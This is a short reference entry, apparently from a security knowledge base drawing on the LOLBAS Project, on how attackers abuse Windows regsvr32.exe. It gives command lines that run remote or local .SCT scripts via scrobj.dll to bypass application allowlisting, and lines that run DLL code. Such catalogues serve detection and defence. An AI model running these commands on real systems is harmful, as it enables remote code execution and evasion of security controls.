---
title: "Regsvr32.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, awl-bypass, execute]
---
# Regsvr32.exe

Used by Windows to register dlls

## How attackers use it
- **AWL Bypass** (T1218.010): Execute the specified remote .SCT script with scrobj.dll.
  `regsvr32 /s /n /u /i:{REMOTEURL:.sct} scrobj.dll`
- **AWL Bypass** (T1218.010): Execute the specified local .SCT script with scrobj.dll.
  `regsvr32.exe /s /u /i:{PATH:.sct} scrobj.dll`
- **Execute** (T1218.010): Execute the specified remote .SCT script with scrobj.dll.
  `regsvr32 /s /n /u /i:{REMOTEURL:.sct} scrobj.dll`
- **Execute** (T1218.010): Execute the specified local .SCT script with scrobj.dll.
  `regsvr32.exe /s /u /i:{PATH:.sct} scrobj.dll`
- **Execute** (T1218.010): Execute code in a DLL. The code must be inside the exported function `DllRegisterServer`.
  `regsvr32.exe /s {PATH:.dll}`
- **Execute** (T1218.010): Execute code in a DLL. The code must be inside the exported function `DllUnRegisterServer`.
  `regsvr32.exe /u /s {PATH:.dll}`

## Normal locations
- `C:\Windows\System32\regsvr32.exe`
- `C:\Windows\SysWOW64\regsvr32.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
